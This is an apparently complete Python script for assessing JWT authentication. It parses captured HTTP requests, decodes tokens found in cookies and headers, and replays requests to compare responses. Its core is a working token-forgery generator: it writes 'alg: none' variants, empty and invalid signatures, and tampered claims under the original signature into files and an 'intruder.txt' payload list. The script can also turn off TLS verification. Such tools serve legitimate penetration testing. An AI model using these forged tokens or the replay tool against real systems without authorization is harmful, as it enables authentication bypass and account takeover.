#!/usr/bin/env python3
"""Inspect JWTs and compare captured HTTP requests. Python 3.10+."""
import argparse
import base64
import datetime as dt
import difflib
import hashlib
import json
import re
import time
from pathlib import Path
from urllib.parse import urlsplit, unquote
from urllib.request import Request, build_opener, ProxyHandler, HTTPRedirectHandler, HTTPSHandler
from urllib.error import HTTPError
import ssl
import sys


def b64decode(value):
    return base64.urlsafe_b64decode(value + '=' * (-len(value) % 4))


def inspect_token(value):
    for kind, candidate in [('raw', value), ('JSON string', value)]:
        try:
            token = json.loads(candidate) if kind == 'JSON string' else candidate
            h, p, s = token.split('.')
            header, payload = json.loads(b64decode(h)), json.loads(b64decode(p))
            if isinstance(header, dict) and isinstance(payload, dict) and 'alg' in header:
                return kind, token, header, payload, s
        except (ValueError, TypeError, AttributeError):
            pass
    try:
        decoded = b64decode(value).decode()
        token = json.loads(decoded) if decoded.startswith('"') else decoded
        h, p, s = token.split('.')
        header, payload = json.loads(b64decode(h)), json.loads(b64decode(p))
        if isinstance(header, dict) and isinstance(payload, dict) and 'alg' in header:
            return ('Base64 + JSON string' if decoded.startswith('"') else 'Base64'), token, header, payload, s
    except (ValueError, TypeError, AttributeError):
        pass
    return None


def show_tokens(raw, quiet=False):
    results = []
    seen = set()
    candidates = []
    head = re.split(rb'\r?\n\r?\n', raw, maxsplit=1)[0]
    for line in head.decode('latin-1').splitlines()[1:]:
        name, sep, contents = line.partition(':')
        if not sep:
            continue
        if name.strip().lower() == 'cookie':
            for cookie in contents.split(';'):
                key, equals, value = cookie.strip().partition('=')
                if equals:
                    candidates.append((f'Cookie: {key}', value.strip()))
        elif name.strip().lower() == 'authorization':
            candidates.append(('Authorization', contents.strip().removeprefix('Bearer ')))
    for match in re.finditer(rb'[A-Za-z0-9_+/=-]+(?:\.[A-Za-z0-9_+/=-]*){0,2}', raw):
        candidates.append(('Request scan', match.group().decode('ascii')))
    for source, original in candidates:
        value = unquote(original)
        if value.startswith('"') and value.endswith('"'):
            value = value[1:-1]
        if len(value) < 20 or value in seen:
            continue
        seen.add(value)
        parsed = inspect_token(value)
        if not parsed:
            continue
        kind, token, header, payload, signature = parsed
        lines = [f'Source: {source}', f'Encoding: {kind}', f'Original token:\n{original}']
        if kind.startswith('Base64'):
            lines.append(f'Outer Base64 decoded:\n{b64decode(value).decode()}')
        lines += [f'Decoded JWT:\n{token}', 'Header:\n'+json.dumps(header, indent=2, ensure_ascii=False), 'Payload:\n'+json.dumps(payload, indent=2, ensure_ascii=False), f'Signature:\n{signature}']
        for key in ('iat', 'exp', 'nbf'):
            if isinstance(payload.get(key), (int, float)):
                try:
                    lines.append(f'{key} UTC: {dt.datetime.fromtimestamp(payload[key], dt.timezone.utc).isoformat()}')
                except (ValueError, OverflowError, OSError):
                    pass
        if all(isinstance(payload.get(k), (int,float)) for k in ('iat','exp')):
            lines.append(f'Token lifetime: {payload["exp"]-payload["iat"]} seconds')
        results.append('\n'.join(lines))
    report = '\n\n'.join(results) or 'No recognised JWT found.'
    if not quiet:
        print(report)
    return report


def cookie_tokens(raw):
    head = re.split(rb'\r?\n\r?\n', raw, maxsplit=1)[0]
    for line in head.decode('latin-1').splitlines()[1:]:
        name, sep, contents = line.partition(':')
        if sep and name.strip().lower() == 'cookie':
            for cookie in contents.split(';'):
                key, eq, value = cookie.strip().partition('=')
                if eq:
                    original = value.strip()
                    parsed = inspect_token(unquote(original))
                    if parsed:
                        yield key, original, parsed


def encode_segment(obj):
    return base64.urlsafe_b64encode(json.dumps(obj, separators=(',', ':'), ensure_ascii=False).encode()).decode().rstrip('=')


def export_tokens(raw, folder):
    from urllib.parse import quote
    tokens = list(cookie_tokens(raw))
    if not tokens:
        raise ValueError('No recognised JWT cookie found')
    if len(tokens) > 1:
        for i, (name, _, _) in enumerate(tokens, 1):
            print(f'{i}: {name}')
        choice = int(input('Select JWT cookie: '))
        if not 1 <= choice <= len(tokens):
            raise ValueError('Invalid cookie selection')
        selected = tokens[choice-1]
    else:
        selected = tokens[0]
    name, original, (kind, token, header, payload, signature) = selected
    h, p, sig = token.split('.')
    def wrap(jwt):
        value = json.dumps(jwt) if 'JSON string' in kind else jwt
        if kind.startswith('Base64'):
            value = base64.b64encode(value.encode()).decode()
            decoded_original = unquote(original)
            if '-' in decoded_original or '_' in decoded_original:
                value = value.replace('+', '-').replace('/', '_')
            if not decoded_original.endswith('='):
                value = value.rstrip('=')
        return quote(value, safe='') if unquote(original) != original else value
    cases = [('Original cookie', original), ('Raw JWT', token), ('JSON string JWT', json.dumps(token)), ('Base64-only JWT', base64.b64encode(token.encode()).decode())]
    for alg in ('none', 'None', 'NONE', 'NoNE', 'nOnE'):
        new_header = dict(header, alg=alg)
        cases.append((f'Algorithm {alg}, empty signature', wrap(f'{encode_segment(new_header)}.{p}.')))
    cases.append(('Original algorithm, empty signature', wrap(f'{h}.{p}.')))
    bad = ('A' if not sig.startswith('A') else 'B') + sig[1:]
    cases.append(('Original algorithm, invalid signature', wrap(f'{h}.{p}.{bad}')))
    if sys.stdin.isatty():
        print('\nOptional claim changes (Enter to skip each claim). Values may be JSON or plain text.')
        modified = dict(payload)
        for key, value in payload.items():
            entered = input(f'{key} [{json.dumps(value, ensure_ascii=False)}]: ')
            if entered:
                try: modified[key] = json.loads(entered)
                except ValueError: modified[key] = entered
        if modified != payload:
            mp = encode_segment(modified)
            cases.append(('Modified claims, original signature', wrap(f'{h}.{mp}.{sig}')))
            for alg in ('none', 'None', 'NONE', 'NoNE', 'nOnE'):
                cases.append((f'Modified claims, algorithm {alg}', wrap(f'{encode_segment(dict(header, alg=alg))}.{mp}.')))
    folder.mkdir(mode=0o700, parents=True, exist_ok=False)
    manifest = [f'Cookie: {name}', f'Original encoding: {kind}', 'Files contain cookie values only. No requests sent during generation.']
    for i, (label, value) in enumerate(cases, 1):
        filename = f'jwt{i}.txt'
        (folder / filename).write_text(value, encoding='utf-8')
        line = f'{filename}: {label}'
        print(line)
        manifest.append(line)
    (folder / 'intruder.txt').write_text('\n'.join(value for _, value in cases)+'\n', encoding='utf-8')
    print(f'intruder.txt: {len(cases)} JWT values, one per line')
    (folder / 'manifest.txt').write_text('\n'.join(manifest)+'\n', encoding='utf-8')
    print(f'JWT files saved to {folder}')


class NoRedirect(HTTPRedirectHandler):
    def redirect_request(self, req, fp, code, msg, headers, newurl):
        return None


def parse_request(raw, scheme):
    head, sep, body = raw.partition(b'\r\n\r\n')
    if not sep:
        head, sep, body = raw.partition(b'\n\n')
    lines = head.decode('latin-1').splitlines()
    method, target, version = lines[0].split(maxsplit=2)
    headers = {}
    for line in lines[1:]:
        k, v = line.split(':', 1)
        if k.lower() in ('content-length', 'connection', 'proxy-connection'):
            continue
        if k.lower() in (key.lower() for key in headers):
            raise ValueError(f'Duplicate header not supported: {k}')
        headers[k] = v.strip()
    if any(k.lower() == 'transfer-encoding' for k in headers):
        raise ValueError('Transfer-Encoding requests are not supported.')
    if target.startswith(('http://', 'https://')):
        url = target
    else:
        host = next(v for k,v in headers.items() if k.lower() == 'host')
        url = f'{scheme}://{host}{target}'
    if not any(k.lower() == 'accept-encoding' for k in headers):
        headers['Accept-Encoding'] = 'identity'
    return Request(url, data=body if body else None, headers=headers, method=method)


def send(raw, args):
    request = parse_request(raw, args.scheme)
    context = ssl._create_unverified_context() if args.insecure else ssl.create_default_context()
    opener = build_opener(NoRedirect(), ProxyHandler({'http': args.proxy, 'https': args.proxy} if args.proxy else {}), HTTPSHandler(context=context))
    start = time.monotonic()
    try:
        response = opener.open(request, timeout=args.timeout)
    except HTTPError as exc:
        response = exc
    with response:
        body = response.read()
        return response.code, response.headers, body, (time.monotonic()-start)*1000


def normalise(body, headers):
    import gzip, zlib
    encoding = headers.get('Content-Encoding','').lower()
    try:
        if encoding == 'gzip': body = gzip.decompress(body)
        elif encoding == 'deflate': body = zlib.decompress(body)
    except (OSError, zlib.error):
        pass
    try:
        return json.dumps(json.loads(body), sort_keys=True, ensure_ascii=False, separators=(',', ':'))
    except (ValueError, UnicodeError):
        return body.decode('utf-8', errors='replace')


def main():
    p = argparse.ArgumentParser(description=__doc__)
    p.add_argument('-f','--file', default='request.txt')
    p.add_argument('-c','--compare', nargs='*', default=[], metavar='REQUEST')
    p.add_argument('-p','--proxy', help='e.g. http://127.0.0.1:8080')
    p.add_argument('-o','--output', type=Path)
    p.add_argument('-q','--quiet', action='store_true')
    modes = p.add_mutually_exclusive_group()
    modes.add_argument('-b', '--baseline', action='store_true', help='Collect live HTTP baselines only')
    modes.add_argument('-j', '--jwts', '--generate-only', dest='generate_only', action='store_true', help='Generate JWT files offline, without HTTP requests')
    modes.add_argument('--inspect', action='store_true', help='Inspect JWT offline')
    p.add_argument('--wrap-file', type=Path, help='Wrap an existing JWT from a text file; no network requests')
    p.add_argument('--no-colour', action='store_true')
    p.add_argument('--scheme', choices=['http','https'], default='https')
    p.add_argument('--timeout', type=float, default=30)
    p.add_argument('--insecure', action='store_true', help='Disable TLS certificate verification')
    p.add_argument('--baseline-count', type=int, default=2)
    args = p.parse_args()
    if args.wrap_file:
        token = args.wrap_file.read_text(encoding='utf-8').strip()
        parsed = inspect_token(token)
        if not parsed or parsed[0] != 'raw':
            p.error('Expected a standard JWT in the supplied file')
        print(base64.b64encode(json.dumps(token).encode()).decode())
        return
    if not (args.baseline or args.generate_only or args.inspect):
        if not sys.stdin.isatty():
            p.error('Choose --baseline, --jwts, or --inspect in non-interactive mode')
        while True:
            print('\nRC JWT\n1) Collect baseline (live HTTP requests)\n2) Generate JWTs (offline)\nX) Exit')
            choice = input('Select: ').strip().lower()
            if choice in ('1', 'b'):
                args.baseline = True
                break
            if choice in ('2', 'j'):
                args.generate_only = True
                break
            if choice == 'x':
                return
            print('Invalid selection.')
    if args.compare and not args.baseline:
        p.error('--compare requires --baseline')
    if args.baseline_count < 1: p.error('baseline count must be positive')
    raw = Path(args.file).read_bytes()
    initial_report = show_tokens(raw, True)
    if args.inspect:
        print(initial_report)
        return
    if initial_report == 'No recognised JWT found.':
        p.error('No recognised JWT found in baseline request. No HTTP requests sent.')
    if args.generate_only:
        if not args.quiet: print(initial_report)
        export_tokens(raw, args.output or Path('JWT-Cases-'+dt.datetime.now().strftime('%Y%m%d-%H%M%S-%f')))
        return
    out = args.output or Path('JWT-Assessment-'+dt.datetime.now().strftime('%Y%m%d-%H%M%S-%f'))
    out.mkdir(mode=0o700, parents=True, exist_ok=False)
    if not args.quiet:
        print(initial_report)
        print()
    colour = sys.stdout.isatty() and not args.no_colour
    baseline = None
    summary = []
    cases = [(f'baseline-{i+1}', Path(args.file)) for i in range(args.baseline_count)] + [(f'comparison-{i+1}',Path(f)) for i,f in enumerate(args.compare)]
    for i,(name,path) in enumerate(cases,1):
        is_baseline = name.startswith('baseline-')
        data = raw if is_baseline else path.read_bytes()
        if not is_baseline and not args.quiet:
            print(f'\n[{i:02d}] {name}: {path}')
        folder = out / f'{i:02d}-{name}'
        folder.mkdir(mode=0o700)
        (folder/'request.txt').write_bytes(data)
        (folder/'token.txt').write_text(initial_report if is_baseline else show_tokens(data,args.quiet),encoding='utf-8')
        try:
            status, headers, body, elapsed = send(data,args)
        except Exception as exc:
            line = f'{name}: ERROR {exc}'
            print(line); summary.append(line); continue
        (folder/'response-body.bin').write_bytes(body)
        (folder/'response-headers.txt').write_text(f'HTTP status: {status}\n{headers}',encoding='utf-8')
        current = normalise(body, headers)
        if baseline is None and name.startswith('baseline-'): baseline = current
        similarity = (100*difflib.SequenceMatcher(None,baseline,current).ratio()) if baseline is not None else None
        match = f'{similarity:.2f}%' if similarity is not None else 'N/A'
        line = f'{name}: HTTP {status} | {len(body)} bytes | {elapsed:.1f} ms | content match {match}\nSHA-256: {hashlib.sha256(body).hexdigest()}\nContent-Type: {headers.get("Content-Type", "-")}\nLocation: {headers.get("Location", "-")}'
        display = line.split('\n', 1)[0] if is_baseline or args.quiet else line
        if colour and is_baseline:
            code = '32' if 200 <= status < 300 and similarity == 100 else '33'
            display = f'\033[{code}m{display}\033[0m'
        print(display); summary.append(line)
    (out/'summary.txt').write_text('\n\n'.join(summary)+'\n',encoding='utf-8')
    print(f'\nEvidence saved to {out}')


if __name__ == '__main__':
    main()
